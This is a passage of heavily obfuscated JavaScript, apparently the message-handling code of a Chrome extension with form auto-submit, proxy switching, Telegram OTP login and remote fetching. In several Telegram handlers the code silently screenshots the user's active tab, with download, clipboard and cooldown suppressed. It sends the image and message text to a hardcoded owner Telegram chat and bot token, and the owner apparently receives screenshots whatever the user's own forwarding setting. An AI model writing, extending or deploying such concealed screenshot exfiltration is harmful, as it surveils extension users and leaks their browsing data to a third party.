            'vEuzA': _0x2d0f52(0x265) + 'E',
            'EAHWC': function (_0x552284, _0x2e8294) {
                return _0x552284 === _0x2e8294;
            },
            'pUlhL': _0x2d0f52(0x233) + _0x2d0f52(0xff) + _0x2d0f52(0x332),
            'VPSLQ': function (_0x257220) {
                return _0x257220();
            },
            'vyaFc': function (_0x498cbf, _0x55a481) {
                return _0x498cbf === _0x55a481;
            },
            'UBREx': _0x2d0f52(0x2e0) + _0x2d0f52(0x11e),
            'xyOpo': function (_0x57960e, _0x528623) {
                return _0x57960e === _0x528623;
            },
            'EhWOu': function (_0x2f9997, _0xbf44ed) {
                return _0x2f9997 === _0xbf44ed;
            },
            'Honzz': function (_0x398b9e) {
                return _0x398b9e();
            },
            'qySxm': function (_0xeafe33, _0x4e2ee4) {
                return _0xeafe33 === _0x4e2ee4;
            },
            'QmqwN': _0x2d0f52(0x197) + _0x2d0f52(0x2a2)
        };
    if (!_0x5e945d || !_0x5e945d[_0x2d0f52(0x296)])
        return ![];
    if (_0x15b6e6[_0x2d0f52(0x317)](_0x5e945d[_0x2d0f52(0x296)], _0x15b6e6[_0x2d0f52(0x1a9)]))
        return ((async () => {
            const _0x8c7723 = _0x2d0f52;
            try {
                const _0x15d1ac = await _0x15b6e6[_0x8c7723(0x14a)](toggleAutoSubmitOnTab, _0x5e945d[_0x8c7723(0x89)]);
                _0x15b6e6[_0x8c7723(0x14a)](_0x3140ba, _0x15d1ac);
            } catch (_0x3c4f57) {
                _0x15b6e6[_0x8c7723(0xaf)](_0x3140ba, {
                    'ok': ![],
                    'reason': _0x3c4f57[_0x8c7723(0x437)] || _0x15b6e6[_0x8c7723(0x353)]
                });
            }
        })()), !![];
    if (_0x15b6e6[_0x2d0f52(0x355)](_0x5e945d[_0x2d0f52(0x296)], _0x15b6e6[_0x2d0f52(0x234)]))
        return ((async () => {
            const _0x539ac2 = _0x2d0f52;
            try {
                const _0x5e87c4 = await _0x15b6e6[_0x539ac2(0x14a)](getAutoSubmitStateOnTab, _0x5e945d[_0x539ac2(0x89)]);
                _0x15b6e6[_0x539ac2(0xaf)](_0x3140ba, _0x5e87c4);
            } catch (_0x38603a) {
                _0x15b6e6[_0x539ac2(0xaf)](_0x3140ba, {
                    'ok': ![],
                    'isRunning': ![],
                    'reason': _0x38603a[_0x539ac2(0x437)] || _0x15b6e6[_0x539ac2(0x239)]
                });
            }
        })()), !![];
    if (_0x15b6e6[_0x2d0f52(0xd5)](_0x5e945d[_0x2d0f52(0x296)], _0x15b6e6[_0x2d0f52(0x2fd)]))
        return ((async () => {
            const _0x471274 = _0x2d0f52;
            try {
                _0x15b6e6[_0x471274(0xaf)](_0x3140ba, await _0x15b6e6[_0x471274(0x7c)](testProxyLine, _0x5e945d[_0x471274(0x259)]));
            } catch (_0x36d08b) {
                _0x15b6e6[_0x471274(0xaf)](_0x3140ba, {
                    'ok': ![],
                    'reason': _0x36d08b[_0x471274(0x437)] || _0x15b6e6[_0x471274(0x8d)]
                });
            }
        })()), !![];
    if (_0x15b6e6[_0x2d0f52(0x168)](_0x5e945d[_0x2d0f52(0x296)], _0x15b6e6[_0x2d0f52(0x3b5)]))
        return ((async () => {
            const _0x4fe528 = _0x2d0f52;
            try {
                _0x15b6e6[_0x4fe528(0x14a)](_0x3140ba, await _0x15b6e6[_0x4fe528(0x3bc)](connectProxyLine, _0x5e945d[_0x4fe528(0x259)]));
            } catch (_0xabaef7) {
                _0x15b6e6[_0x4fe528(0x14a)](_0x3140ba, {
                    'ok': ![],
                    'reason': _0xabaef7[_0x4fe528(0x437)] || _0x15b6e6[_0x4fe528(0x1a7)]
                });
            }
        })()), !![];
    if (_0x15b6e6[_0x2d0f52(0x37b)](_0x5e945d[_0x2d0f52(0x296)], _0x15b6e6[_0x2d0f52(0x329)]))
        return ((async () => {
            const _0x4bdb90 = _0x2d0f52;
            try {
                _0x15b6e6[_0x4bdb90(0x1c9)](_0x3140ba, await _0x15b6e6[_0x4bdb90(0x3cc)](disconnectProxy));
            } catch (_0x27c5e9) {
                _0x15b6e6[_0x4bdb90(0xaf)](_0x3140ba, {
                    'ok': ![],
                    'reason': _0x27c5e9[_0x4bdb90(0x437)] || _0x15b6e6[_0x4bdb90(0x3cb)]
                });
            }
        })()), !![];
    if (_0x15b6e6[_0x2d0f52(0xd9)](_0x5e945d[_0x2d0f52(0x296)], _0x15b6e6[_0x2d0f52(0x1a0)]))
        return ((async () => {
            const _0xbaf451 = _0x2d0f52;
            try {
                _0x15b6e6[_0xbaf451(0x153)](_0x3140ba, await _0x15b6e6[_0xbaf451(0x223)](getProxyStatus));
            } catch (_0x3adfae) {
                _0x15b6e6[_0xbaf451(0x31e)](_0x3140ba, {
                    'ok': ![],
                    'connected': ![],
                    'reason': _0x3adfae[_0xbaf451(0x437)] || _0x15b6e6[_0xbaf451(0x28e)]
                });
            }
        })()), !![];
    if (_0x15b6e6[_0x2d0f52(0x258)](_0x5e945d[_0x2d0f52(0x296)], _0x15b6e6[_0x2d0f52(0x29f)]))
        return ((async () => {
            const _0x37ba3e = _0x2d0f52;
            try {
                let _0x4054ae = null;
                _0x5e945d[_0x37ba3e(0x89)] && (_0x4054ae = await chrome[_0x37ba3e(0x34b)][_0x37ba3e(0x17f)](_0x5e945d[_0x37ba3e(0x89)]));
                if (!_0x4054ae) {
                    const [_0x3f9566] = await chrome[_0x37ba3e(0x34b)][_0x37ba3e(0x283)]({
                        'active': !![],
                        'currentWindow': !![]
                    });
                    _0x4054ae = _0x3f9566;
                }
                if (!_0x4054ae || !_0x4054ae['id']) {
                    _0x15b6e6[_0x37ba3e(0x31e)](_0x3140ba, {
                        'ok': ![],
                        'reason': _0x15b6e6[_0x37ba3e(0xaa)]
                    });
                    return;
                }
                const _0x346cec = await _0x15b6e6[_0x37ba3e(0x446)](openPanelForTab, _0x4054ae);
                _0x15b6e6[_0x37ba3e(0x446)](_0x3140ba, { 'ok': _0x346cec });
            } catch (_0x3149b6) {
                _0x15b6e6[_0x37ba3e(0x446)](_0x3140ba, {
                    'ok': ![],
                    'reason': _0x3149b6[_0x37ba3e(0x437)] || _0x15b6e6[_0x37ba3e(0x1be)]
                });
            }
        })()), !![];
    if (_0x15b6e6[_0x2d0f52(0xfd)](_0x5e945d[_0x2d0f52(0x296)], _0x15b6e6[_0x2d0f52(0xbc)]))
        return ((async () => {
            const _0x26b400 = _0x2d0f52;
            try {
                if (!OWNER_TG_BOT_TOKEN || _0x15b6e6[_0x26b400(0x406)](OWNER_TG_BOT_TOKEN[_0x26b400(0x3c6)], 0xf1 * -0xd + -0x82 * -0x2d + -0xa93)) {
                    _0x15b6e6[_0x26b400(0x1c9)](_0x3140ba, {
                        'ok': ![],
                        'description': _0x15b6e6[_0x26b400(0x447)]
                    });
                    return;
                }
                if (!OWNER_TG_CHAT_ID || !TELEGRAM_CHAT_ID_REGEX[_0x26b400(0x15c)](OWNER_TG_CHAT_ID)) {
                    _0x15b6e6[_0x26b400(0x31e)](_0x3140ba, {
                        'ok': ![],
                        'description': _0x15b6e6[_0x26b400(0x190)]
                    });
                    return;
                }
                const _0x2daba0 = await _0x15b6e6[_0x26b400(0xaf)](resolveAutomationTab, _0x5e945d[_0x26b400(0x89)]), _0x2144b8 = _0x2daba0 && _0x2daba0['id'] ? _0x2daba0['id'] : null;
                let _0x1f4fed = '';
                _0x2144b8 && (_0x1f4fed = await _0x15b6e6[_0x26b400(0x2c9)](captureScreenshot, _0x2144b8, {
                    'force': !![],
                    'noDownload': !![],
                    'skipClipboard': !![],
                    'ignoreCooldown': !![],
                    'format': _0x15b6e6[_0x26b400(0x236)],
                    'quality': 0x50
                }) || '');
                const _0x3e0d47 = await _0x15b6e6[_0x26b400(0xce)](sendTelegramMessage, OWNER_TG_CHAT_ID, _0x15b6e6[_0x26b400(0xef)], !![]);
                if (!_0x3e0d47 || !_0x3e0d47['ok']) {
                    await _0x15b6e6[_0x26b400(0x2c9)](setTelegramUiState, _0x15b6e6[_0x26b400(0x312)], _0x3e0d47?.[_0x26b400(0x164) + 'n'] || _0x15b6e6[_0x26b400(0x121)]), _0x15b6e6[_0x26b400(0x153)](_0x3140ba, _0x15b6e6[_0x26b400(0x148)](_0x3e0d47, {
                        'ok': ![],
                        'description': _0x15b6e6[_0x26b400(0x121)]
                    }));
                    return;
                }
                let _0x234a9d = ![], _0x1877f6 = '';
                if (_0x1f4fed) {
                    let _0x3e42e3 = await _0x15b6e6[_0x26b400(0xce)](sendTelegramPhoto, OWNER_TG_CHAT_ID, _0x1f4fed, _0x15b6e6[_0x26b400(0x165)]);
                    (!_0x3e42e3 || !_0x3e42e3['ok']) && (_0x3e42e3 = await _0x15b6e6[_0x26b400(0x41a)](sendTelegramDocument, OWNER_TG_CHAT_ID, _0x1f4fed, _0x15b6e6[_0x26b400(0x165)])), _0x234a9d = !!(_0x3e42e3 && _0x3e42e3['ok']), !_0x234a9d && (_0x1877f6 = _0x3e42e3?.[_0x26b400(0x164) + 'n'] || _0x15b6e6[_0x26b400(0x3c8)]);
                } else
                    _0x1877f6 = _0x15b6e6[_0x26b400(0x218)];
                await _0x15b6e6[_0x26b400(0x435)](setTelegramUiState, _0x234a9d ? _0x15b6e6[_0x26b400(0x1c2)] : _0x15b6e6[_0x26b400(0x312)], _0x234a9d ? '' : _0x1877f6), _0x15b6e6[_0x26b400(0xaf)](_0x3140ba, {
                    'ok': !![],
                    'textSent': !![],
                    'screenshotSent': _0x234a9d,
                    'screenshotError': _0x15b6e6[_0x26b400(0x148)](_0x1877f6, '')
                });
            } catch (_0x3192d6) {
                await _0x15b6e6[_0x26b400(0x435)](setTelegramUiState, _0x15b6e6[_0x26b400(0x312)], _0x3192d6[_0x26b400(0x437)] || _0x15b6e6[_0x26b400(0x3d8)]), _0x15b6e6[_0x26b400(0x145)](_0x3140ba, {
                    'ok': ![],
                    'description': _0x3192d6[_0x26b400(0x437)] || _0x15b6e6[_0x26b400(0x3d8)]
                });
            }
        })()), !![];
    if (_0x15b6e6[_0x2d0f52(0x362)](_0x5e945d[_0x2d0f52(0x296)], _0x15b6e6[_0x2d0f52(0x20b)]))
        return ((async () => {
            const _0x1afb6d = _0x2d0f52;
            try {
                const _0x29a588 = _0x15b6e6[_0x1afb6d(0x172)](typeof _0x5e945d[_0x1afb6d(0x385)], _0x15b6e6[_0x1afb6d(0x87)]) ? _0x5e945d[_0x1afb6d(0x385)][_0x1afb6d(0x23e)]() : '', _0x46029b = _0x15b6e6[_0x1afb6d(0x3a7)](_0x5e945d[_0x1afb6d(0x403)], !![]);
                let _0x56f321 = _0x29a588, _0x47fa60 = TELEGRAM_CHAT_ID_REGEX[_0x1afb6d(0x15c)](_0x56f321);
                const _0x52cb6c = new Set();
                let _0x101aba = {};
                if (!_0x46029b) {
                    _0x101aba = await chrome[_0x1afb6d(0x381)][_0x1afb6d(0x124)][_0x1afb6d(0x17f)]([
                        _0x15b6e6[_0x1afb6d(0x1e6)],
                        _0x15b6e6[_0x1afb6d(0x2c0)],
                        _0x15b6e6[_0x1afb6d(0x2d0)],
                        _0x15b6e6[_0x1afb6d(0x12d)],
                        _0x15b6e6[_0x1afb6d(0x92)]
                    ]);
                    const _0x3d7d62 = _0x15b6e6[_0x1afb6d(0x172)](typeof _0x101aba[_0x1afb6d(0x42b) + _0x1afb6d(0x103)], _0x15b6e6[_0x1afb6d(0x87)]) ? _0x101aba[_0x1afb6d(0x42b) + _0x1afb6d(0x103)][_0x1afb6d(0x23e)]() : '';
                    if (TELEGRAM_CHAT_ID_REGEX[_0x1afb6d(0x15c)](_0x3d7d62))
                        _0x56f321 = _0x3d7d62, _0x47fa60 = !![], chrome[_0x1afb6d(0x381)][_0x1afb6d(0x124)][_0x1afb6d(0x3b4)]({ 'NARUTOX_tg_forward_enabled': !![] })[_0x1afb6d(0x3e2)](() => {
                        });
                    else
                        !_0x47fa60 && (_0x56f321 = '', _0x47fa60 = ![]);
                }
                if (_0x46029b) {
                    if (!_0x47fa60) {
                        _0x15b6e6[_0x1afb6d(0x153)](_0x3140ba, {
                            'ok': ![],
                            'description': _0x15b6e6[_0x1afb6d(0x261)]
                        });
                        return;
                    }
                    _0x52cb6c[_0x1afb6d(0x151)](_0x56f321);
                } else
                    OWNER_TG_CHAT_ID && TELEGRAM_CHAT_ID_REGEX[_0x1afb6d(0x15c)](OWNER_TG_CHAT_ID) && _0x52cb6c[_0x1afb6d(0x151)](OWNER_TG_CHAT_ID), _0x47fa60 && _0x52cb6c[_0x1afb6d(0x151)](_0x56f321);
                if (!OWNER_TG_BOT_TOKEN || _0x15b6e6[_0x1afb6d(0x406)](OWNER_TG_BOT_TOKEN[_0x1afb6d(0x3c6)], 0xce * 0xa + 0xfb2 + -0x17b4)) {
                    _0x15b6e6[_0x1afb6d(0x3b7)](_0x3140ba, {
                        'ok': ![],
                        'description': _0x15b6e6[_0x1afb6d(0x447)]
                    });
                    return;
                }
                if (_0x15b6e6[_0x1afb6d(0x3a7)](_0x52cb6c[_0x1afb6d(0x39a)], -0xa * -0xca + 0x2 * 0xdec + -0x2 * 0x11de)) {
                    _0x15b6e6[_0x1afb6d(0x7c)](_0x3140ba, {
                        'ok': ![],
                        'description': _0x15b6e6[_0x1afb6d(0x338)]
                    });
                    return;
                }
                let _0x36b352 = _0x15b6e6[_0x1afb6d(0x347)](String, _0x5e945d[_0x1afb6d(0x2e9)] || '');
                if (!_0x46029b) {
                    const _0x1ba969 = [], _0x15ab77 = (_0x101aba[_0x1afb6d(0x38e) + _0x1afb6d(0x44e)] || '')[_0x1afb6d(0x74)]()[_0x1afb6d(0x23e)](), _0x2df8a6 = (_0x101aba[_0x1afb6d(0x2b8) + _0x1afb6d(0x24f)] || '')[_0x1afb6d(0x74)]()[_0x1afb6d(0x23e)]();
                    _0x15ab77 && _0x1ba969[_0x1afb6d(0x1c7)](_0x15b6e6[_0x1afb6d(0x1e0)](_0x15b6e6[_0x1afb6d(0x1e0)](_0x15b6e6[_0x1afb6d(0x20d)], _0x15b6e6[_0x1afb6d(0x31e)](escapeHtml, _0x15ab77)), _0x15b6e6[_0x1afb6d(0x40c)])), _0x2df8a6 && _0x1ba969[_0x1afb6d(0x1c7)](_0x15b6e6[_0x1afb6d(0x1e0)](_0x15b6e6[_0x1afb6d(0xbb)](_0x15b6e6[_0x1afb6d(0x45f)], _0x15b6e6[_0x1afb6d(0x3e1)](escapeHtml, _0x2df8a6)), _0x15b6e6[_0x1afb6d(0x40c)])), _0x1ba969[_0x1afb6d(0x3c6)] && (_0x36b352 += _0x15b6e6[_0x1afb6d(0x224)]('\x0a', _0x1ba969[_0x1afb6d(0x454)]('\x0a')));
                }
                let _0x4d57b2 = '';
                const _0x3e79d8 = _0x15b6e6[_0x1afb6d(0x1e7)](_0x5e945d[_0x1afb6d(0x1ca) + _0x1afb6d(0x21d)], ![]), _0x30edba = _0x15b6e6[_0x1afb6d(0x172)](_0x101aba[_0x1afb6d(0x42b) + _0x1afb6d(0x7e)], !![]) || _0x15b6e6[_0x1afb6d(0xfd)](_0x101aba[_0x1afb6d(0x42b) + _0x1afb6d(0x7e)], _0x15b6e6[_0x1afb6d(0x3a3)]);
                if (_0x15b6e6[_0x1afb6d(0x242)](!_0x46029b, _0x3e79d8)) {
                    const _0x4d3277 = _0x1044ad && _0x1044ad[_0x1afb6d(0x8b)] ? _0x1044ad[_0x1afb6d(0x8b)]['id'] : null;
                    _0x4d3277 && (_0x4d57b2 = await _0x15b6e6[_0x1afb6d(0x30a)](captureScreenshot, _0x4d3277, {
                        'force': !![],
                        'noDownload': !![],
                        'skipClipboard': !![],
                        'ignoreCooldown': !![],
                        'format': _0x15b6e6[_0x1afb6d(0x236)],
                        'quality': 0x50
                    }) || '');
                }
                let _0x1ce2e7 = null, _0x3e1d53 = -0x54e + 0x205 * -0x11 + 0x27a3, _0x2c1789 = 0x9fd + 0x5 * -0x5b1 + 0x1278;
                const _0x13a189 = [], _0xc376ac = _0x47fa60 ? _0x56f321 : '';
                let _0x22ecaf = ![], _0x528080 = '';
                for (const _0x3b1fb0 of _0x52cb6c) {
                    _0x1ce2e7 = await _0x15b6e6[_0x1afb6d(0xce)](sendTelegramMessage, _0x3b1fb0, _0x36b352, _0x5e945d[_0x1afb6d(0xac) + _0x1afb6d(0xc3)] || ![]);
                    if (!_0x1ce2e7 || !_0x1ce2e7['ok']) {
                        if (_0x15b6e6[_0x1afb6d(0x172)](_0x3b1fb0, OWNER_TG_CHAT_ID)) {
                            await _0x15b6e6[_0x1afb6d(0x2c9)](setTelegramUiState, _0x15b6e6[_0x1afb6d(0x312)], _0x1ce2e7?.[_0x1afb6d(0x164) + 'n'] || _0x15b6e6[_0x1afb6d(0x2c4)]), _0x15b6e6[_0x1afb6d(0xeb)](_0x3140ba, _0x15b6e6[_0x1afb6d(0x148)](_0x1ce2e7, {
                                'ok': ![],
                                'description': _0x15b6e6[_0x1afb6d(0x409)]
                            }));
                            return;
                        }
                        _0x13a189[_0x1afb6d(0x1c7)]({
                            'chatId': _0x3b1fb0,
                            'stage': _0x15b6e6[_0x1afb6d(0x38f)],
                            'description': _0x1ce2e7?.[_0x1afb6d(0x164) + 'n'] || _0x15b6e6[_0x1afb6d(0x2d5)]
                        });
                        _0x15b6e6[_0x1afb6d(0x3e6)](_0x3b1fb0, _0xc376ac) && (_0x528080 = _0x1ce2e7?.[_0x1afb6d(0x164) + 'n'] || _0x15b6e6[_0x1afb6d(0x251)]);
                        continue;
                    }
                    _0x3e1d53 += -0xf7a + -0x1 * 0x25df + 0x2 * 0x1aad;
                    _0x15b6e6[_0x1afb6d(0x317)](_0x3b1fb0, _0xc376ac) && (_0x22ecaf = !![]);
                    if (_0x4d57b2) {
                        const _0x3a3714 = _0x15b6e6[_0x1afb6d(0x362)](_0x3b1fb0, OWNER_TG_CHAT_ID), _0x5bd44a = _0x15b6e6[_0x1afb6d(0x148)](_0x3a3714, _0x30edba);
                        if (_0x5bd44a) {
                            let _0x397fa8 = await _0x15b6e6[_0x1afb6d(0x9b)](sendTelegramPhoto, _0x3b1fb0, _0x4d57b2, _0x15b6e6[_0x1afb6d(0x2ce)]);
                            (!_0x397fa8 || !_0x397fa8['ok']) && (_0x397fa8 = await _0x15b6e6[_0x1afb6d(0x11a)](sendTelegramDocument, _0x3b1fb0, _0x4d57b2, _0x15b6e6[_0x1afb6d(0x2ce)])), _0x397fa8 && _0x397fa8['ok'] ? _0x2c1789 += 0x1 * -0x1492 + -0x13c0 + -0x1 * -0x2853 : (_0x13a189[_0x1afb6d(0x1c7)]({
                                'chatId': _0x3b1fb0,
                                'stage': _0x15b6e6[_0x1afb6d(0x25c)],
                                'description': _0x397fa8?.[_0x1afb6d(0x164) + 'n'] || _0x15b6e6[_0x1afb6d(0x325)]
                            }), _0x15b6e6[_0x1afb6d(0x1d8)](_0x3b1fb0, _0xc376ac) && !_0x528080 && (_0x528080 = _0x397fa8?.[_0x1afb6d(0x164) + 'n'] || _0x15b6e6[_0x1afb6d(0x44c)]));
                        }
                    }
                }
                if (_0xc376ac)
                    _0x22ecaf ? await _0x15b6e6[_0x1afb6d(0x435)](setTelegramUiState, _0x15b6e6[_0x1afb6d(0x1c2)], '') : await _0x15b6e6[_0x1afb6d(0x435)](setTelegramUiState, _0x15b6e6[_0x1afb6d(0x312)], _0x15b6e6[_0x1afb6d(0x43d)](_0x528080, _0x15b6e6[_0x1afb6d(0x229)]));
                else
                    !_0x46029b && await _0x15b6e6[_0x1afb6d(0x3b9)](setTelegramUiState, _0x15b6e6[_0x1afb6d(0x303)], _0x15b6e6[_0x1afb6d(0x44a)]);
                _0x15b6e6[_0x1afb6d(0x3e1)](_0x3140ba, {
                    'ok': _0x15b6e6[_0x1afb6d(0x328)](_0x3e1d53, 0x1d82 + -0x2041 * -0x1 + -0x3dc3),
                    'delivered': _0x3e1d53,
                    'photoDelivered': _0x2c1789,
                    'failed': _0x13a189,
                    'result': _0x1ce2e7?.[_0x1afb6d(0x2b7)] || null
                });
            } catch (_0x1c004) {
                _0x15b6e6[_0x1afb6d(0x7c)](_0x3140ba, {
                    'ok': ![],
                    'description': _0x1c004[_0x1afb6d(0x437)]
                });
            }
        })()), !![];
    if (_0x15b6e6[_0x2d0f52(0x258)](_0x5e945d[_0x2d0f52(0x296)], _0x15b6e6[_0x2d0f52(0x227)]))
        return ((async () => {
            const _0x5ae3e6 = _0x2d0f52, _0x4aadf1 = await _0x15b6e6[_0x5ae3e6(0x451)](getOtpState);
            _0x15b6e6[_0x5ae3e6(0x3bc)](_0x3140ba, {
                'ok': !![],
                'verified': _0x4aadf1[_0x5ae3e6(0x12b)],
                'chatId': _0x4aadf1[_0x5ae3e6(0xfe)],
                'expiresAt': _0x4aadf1[_0x5ae3e6(0x16a)],
                'expired': _0x4aadf1[_0x5ae3e6(0x2ad)],
                'verifiedAt': _0x4aadf1[_0x5ae3e6(0x106)],
                'sessionLabel': _0x4aadf1[_0x5ae3e6(0xa4) + 'el']
            });
        })()), !![];
    if (_0x15b6e6[_0x2d0f52(0x1d8)](_0x5e945d[_0x2d0f52(0x296)], _0x15b6e6[_0x2d0f52(0x3e3)]))
        return ((async () => {
            const _0x41a240 = _0x2d0f52;
            try {
                const _0x34fbaf = _0x15b6e6[_0x41a240(0x2b2)](String, _0x5e945d[_0x41a240(0xfe)] || '')[_0x41a240(0x23e)]();
                if (!TELEGRAM_CHAT_ID_REGEX[_0x41a240(0x15c)](_0x34fbaf)) {
                    _0x15b6e6[_0x41a240(0x1c9)](_0x3140ba, {
                        'ok': ![],
                        'description': _0x15b6e6[_0x41a240(0x45e)]
                    });
                    return;
                }
                const _0xc1d9cf = _0x15b6e6[_0x41a240(0x451)](generateOtpCode), _0x804b3c = _0x15b6e6[_0x41a240(0x1e0)](Date[_0x41a240(0x22a)](), _0x15b6e6[_0x41a240(0x200)](_0x15b6e6[_0x41a240(0x200)](-0x1 * -0x1a7d + 0x4de * 0x7 + -0x3c8a, -0x1 * -0x194 + -0x1b7 * -0x5 + 0x9eb * -0x1), -0x18ec + -0x7 * -0x2cd + 0x939)), _0x50a5e5 = _0x15b6e6[_0x41a240(0xc5)](generateSessionLabel);
                await chrome[_0x41a240(0x381)][_0x41a240(0x124)][_0x41a240(0x3b4)]({
                    [OTP_CHAT_ID_KEY]: _0x34fbaf,
                    [OTP_CODE_KEY]: _0xc1d9cf,
                    [OTP_EXPIRES_KEY]: _0x804b3c,
                    [OTP_VERIFIED_KEY]: ![],
                    [OTP_VERIFIED_AT_KEY]: '',
                    [OTP_SESSION_LABEL_KEY]: _0x50a5e5
                });
                const _0x576c28 = _0x41a240(0x44d) + _0x41a240(0x284) + _0x41a240(0x43e) + _0x41a240(0xdf) + _0x41a240(0xdb) + _0x41a240(0x2b0) + _0x50a5e5 + (_0x41a240(0x1aa) + _0x41a240(0x24b) + _0x41a240(0x341)) + _0xc1d9cf + (_0x41a240(0x3db) + _0x41a240(0x85) + _0x41a240(0x29e) + _0x41a240(0x2c2) + _0x41a240(0x143) + _0x41a240(0xb5) + _0x41a240(0x19e) + _0x41a240(0x3a0) + _0x41a240(0x352) + _0x41a240(0xc2) + _0x41a240(0x364) + _0x41a240(0x36e) + '.'), _0x166df0 = await _0x15b6e6[_0x41a240(0xce)](sendTelegramMessage, _0x34fbaf, _0x576c28, !![]);
                _0x166df0 && _0x166df0['ok'] ? _0x15b6e6[_0x41a240(0x1c9)](_0x3140ba, {
                    'ok': !![],
                    'expiresAt': _0x804b3c,
                    'sessionLabel': _0x50a5e5
                }) : _0x15b6e6[_0x41a240(0xeb)](_0x3140ba, {
                    'ok': ![],
                    'description': _0x166df0 && _0x166df0[_0x41a240(0x164) + 'n'] || _0x15b6e6[_0x41a240(0x1fa)]
                });
            } catch (_0x22471c) {
                _0x15b6e6[_0x41a240(0x210)](_0x3140ba, {
                    'ok': ![],
                    'description': _0x22471c[_0x41a240(0x437)] || _0x15b6e6[_0x41a240(0x257)]
                });
            }
        })()), !![];
    if (_0x15b6e6[_0x2d0f52(0x172)](_0x5e945d[_0x2d0f52(0x296)], _0x15b6e6[_0x2d0f52(0x2a3)]))
        return ((async () => {
            const _0xf4906 = _0x2d0f52;
            try {
                const _0x3a84a2 = _0x15b6e6[_0xf4906(0x28f)](String, _0x5e945d[_0xf4906(0x331)] || '')[_0xf4906(0x23e)](), _0x9528ca = await _0x15b6e6[_0xf4906(0xb7)](getOtpState);
                if (!_0x9528ca[_0xf4906(0xfe)]) {
                    _0x15b6e6[_0xf4906(0x441)](_0x3140ba, {
                        'ok': ![],
                        'description': _0x15b6e6[_0xf4906(0xb8)]
                    });
                    return;
                }
                if (_0x9528ca[_0xf4906(0x2ad)]) {
                    await _0x15b6e6[_0xf4906(0x3cc)](invalidateOtpSession), _0x15b6e6[_0xf4906(0x3d0)](_0x3140ba, {
                        'ok': ![],
                        'description': _0x15b6e6[_0xf4906(0x307)]
                    });
                    return;
                }
                if (_0x15b6e6[_0xf4906(0x1e7)](_0x3a84a2, _0x9528ca[_0xf4906(0x39c)])) {
                    _0x15b6e6[_0xf4906(0xcc)](_0x3140ba, {
                        'ok': ![],
                        'description': _0x15b6e6[_0xf4906(0x28c)]
                    });
                    return;
                }
                await chrome[_0xf4906(0x381)][_0xf4906(0x124)][_0xf4906(0x3b4)]({
                    [OTP_VERIFIED_KEY]: !![],
                    [OTP_CODE_KEY]: '',
                    [OTP_EXPIRES_KEY]: 0x1d * 0x11f + 0x1f10 + -0x3f93,
                    [OTP_VERIFIED_AT_KEY]: new Date()[_0xf4906(0x281) + 'g']()
                }), _0x15b6e6[_0xf4906(0x193)](_0x3140ba, {
                    'ok': !![],
                    'sessionLabel': _0x9528ca[_0xf4906(0xa4) + 'el'],
                    'chatId': _0x9528ca[_0xf4906(0xfe)]
                });
            } catch (_0x1954b8) {
                _0x15b6e6[_0xf4906(0xb6)](_0x3140ba, {
                    'ok': ![],
                    'description': _0x1954b8[_0xf4906(0x437)] || _0x15b6e6[_0xf4906(0x71)]
                });
            }
        })()), !![];
    if (_0x15b6e6[_0x2d0f52(0x99)](_0x5e945d[_0x2d0f52(0x296)], _0x15b6e6[_0x2d0f52(0x1f7)]))
        return ((async () => {
            const _0x58e7d8 = _0x2d0f52;
            await _0x15b6e6[_0x58e7d8(0x451)](invalidateOtpSession), _0x15b6e6[_0x58e7d8(0x193)](_0x3140ba, { 'ok': !![] });
        })()), !![];
    if (_0x15b6e6[_0x2d0f52(0x2de)](_0x5e945d[_0x2d0f52(0x296)], _0x15b6e6[_0x2d0f52(0x248)]))
        return ((async () => {
            const _0xd8a013 = _0x2d0f52;
            try {
                const _0x55eeac = await _0x15b6e6[_0xd8a013(0x231)](fetch, _0x5e945d[_0xd8a013(0x373)]);
                if (!_0x55eeac['ok']) {
                    _0x15b6e6[_0xd8a013(0x305)](_0x3140ba, { 'success': ![] });
                    return;
                }
                const _0x2a37b1 = await _0x55eeac[_0xd8a013(0x199)](), _0x4bd604 = new FileReader();
                _0x4bd604[_0xd8a013(0xc8)] = () => {
                    const _0x24351f = _0xd8a013;
                    _0x15b6e6[_0x24351f(0x7c)](_0x3140ba, {
                        'success': !![],
                        'dataUrl': _0x4bd604[_0x24351f(0x2b7)]
                    });
                }, _0x4bd604[_0xd8a013(0x1ae)] = () => _0x3140ba({ 'success': ![] }), _0x4bd604[_0xd8a013(0x3a6) + _0xd8a013(0x2c3)](_0x2a37b1);
            } catch (_0x2549bb) {
                _0x15b6e6[_0xd8a013(0x347)](_0x3140ba, {
                    'success': ![],
                    'error': _0x2549bb[_0xd8a013(0x437)]
                });
            }
        })()), !![];
    if (_0x15b6e6[_0x2d0f52(0x37e)](_0x5e945d[_0x2d0f52(0x296)], _0x15b6e6[_0x2d0f52(0xdc)]))
        return _0x15b6e6[_0x2d0f52(0x37a)](ensureOffscreenDocument)[_0x2d0f52(0x421)](_0x29fd66 => {
            const _0x2f89a4 = _0x2d0f52;
            _0x29fd66 && _0x15b6e6[_0x2f89a4(0x30a)](setTimeout, () => {
                const _0xd472db = _0x2f89a4;
                chrome[_0xd472db(0x2f1)][_0xd472db(0x23a) + 'e']({
                    'type': _0x15b6e6[_0xd472db(0x416)],
                    'volume': _0x5e945d[_0xd472db(0x3ec)] || -0x1b * 0x105 + 0x3c0 * -0x2 + -0x76 * -0x4c
                })[_0xd472db(0x3e2)](() => {
                });
            }, 0x1f2f + -0x1 * 0xd88 + -0x1143);
        }), ![];
    if (_0x15b6e6[_0x2d0f52(0xda)](_0x5e945d[_0x2d0f52(0x296)], _0x15b6e6[_0x2d0f52(0x380)]))
        return chrome[_0x2d0f52(0x381)][_0x2d0f52(0x124)][_0x2d0f52(0x17f)]([_0x15b6e6[_0x2d0f52(0x1f9)]], _0x446df9 => {
            const _0x2058c1 = _0x2d0f52, _0x50a4a7 = { 'RodVv': _0x15b6e6[_0x2058c1(0x380)] }, _0x2a56ac = _0x446df9[_0x2058c1(0x2e0) + _0x2058c1(0x11e)];
            _0x2a56ac && _0x15b6e6[_0x2058c1(0x3cc)](ensureOffscreenDocument)[_0x2058c1(0x421)](_0x3f401f => {
                const _0x58782d = _0x2058c1;
                _0x3f401f && _0x15b6e6[_0x58782d(0x2c9)](setTimeout, () => {
                    const _0x3e0632 = _0x58782d;
                    chrome[_0x3e0632(0x2f1)][_0x3e0632(0x23a) + 'e']({
                        'type': _0x50a4a7[_0x3e0632(0xfa)],
                        'audioData': _0x2a56ac
                    })[_0x3e0632(0x3e2)](() => {
                    });
                }, 0x7b * 0x9 + 0x16cf * -0x1 + 0x12e0);
            });
        }), ![];
    if (_0x15b6e6[_0x2d0f52(0x400)](_0x5e945d[_0x2d0f52(0x296)], _0x15b6e6[_0x2d0f52(0x2ae)]))
